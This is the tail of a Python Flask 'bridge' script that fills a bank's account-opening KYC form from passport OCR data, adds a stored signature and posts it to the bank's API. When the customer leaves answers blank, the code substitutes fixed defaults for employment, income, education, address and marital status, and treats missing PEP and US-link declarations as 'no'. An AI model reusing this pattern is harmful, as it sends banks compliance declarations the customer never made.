    values, _, ocr, d = server_form_values()

    def yn(key):
        v = str(d.get(key, "")).lower()
        return "نعم" if v in ("yes", "1", "true", "نعم") else "لا"

    en = [values["en1"], values["en2"], values["en3"], values["en4"]]
    ar = (values.get("_full_ar") or ocr.get("SUDANPASSPORT - CustomerFullNameAr") or "").split()
    ar += [""] * (4 - len(ar))

    FILL = {
        "FirstName in English": en[0], "SecondName in English": en[1],
        "ThirdName in English": en[2], "LastName in English": en[3],
        "FirstName in Arabic": ar[0], "SecondName in Arabic": ar[1],
        "ThirdName in Arabic": ar[2], "LastName in Arabic": ar[3],
        "Customer's FullName": values.get("_full_ar") or ocr.get("SUDANPASSPORT - FULLNAME", ""),
        "Mother's FullName": values.get("_mother_ar") or ocr.get("SUDANPASSPORT - CustomerMotherFullNameAr", ""),
        "National ID No": values.get("_nid") or values["doc_number"],
        "Date of Birth": values["dob"],
        "Gender": values.get("_gender", "ذكر"),
        "Area": d.get("area", "الخرطوم"),
        "City": d.get("city", "الخرطوم"),
        "District": d.get("district", "الشهداء وسوبا"),
        "Details(Street, Block, House No etc)": d.get("address_details")
            or values.get("_address") or ocr.get("SUDANPASSPORT - CustomerAddress", ""),
        "Country of Birth": values["birth_country"],
        "Nationality": values["nationality"],
        "Country of Residence": d.get("residence", values["nationality"]),
        "Educational Qualification": d.get("education", "بكالريوس"),
        "Employment Status": d.get("employment", "موظف"),
        "Primary Source of Income": d.get("income_source", "الراتب"),
        "Additional Income Source": d.get("additional_income", ""),
        "Monthly Income": d.get("monthly_income", ""),
        "Marital Status": d.get("marital", values.get("marital") or "أعزب"),
        "Employer Name": d.get("employer", ""),
        "No of Spouse": d.get("no_spouse", "0"),
        "No of Children": d.get("no_children", "0"),
        "Currency(s)": d.get("currency", "SDG"),
        "CIF Type": d.get("cif_type", "Individual"),
        "Account Type": d.get("account_type", values.get("account_type")),
        "Branch": d.get("branch", values.get("branch")),
        "Language Preference": d.get("language", "Arabic"),
        "Politically Exposed": yn("us_pol"),
        "First Degree Relative Politically Exposed": yn("us_rel"),
        "US Citizen": yn("us_cit"),
        "US Born": yn("us_born"),
        "US Address": yn("us_address"),
        "US Phone": yn("us_phone"),
        "US Transfer": yn("us_transfer"),
        "US Power of Attorney": yn("us_poa"),
    }
    for item in payload["formjson"]["customerdetails"]:
        q = item["Question"]
        if q in FILL:
            item["Answer"] = FILL[q] or ""
    if session.get("signature_b64"):
        payload["Signature"] = session["signature_b64"]

    r = s.post(UA_BASE + "create-customer-account/",
               data=json.dumps(payload, ensure_ascii=False),
               headers=_json_headers(), timeout=300)
    _save_cookies(uid, s)
    return jresp(r, ok_status=False)


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "5000"))
    host = os.environ.get("HOST", "0.0.0.0")
    print(f"[*] BOK + Regula bridge on http://{host}:{port}", flush=True)
    print(f"[*] ecdsa={_HAS_ECDSA}", flush=True)
    app.run(host=host, port=port, debug=False, threaded=True)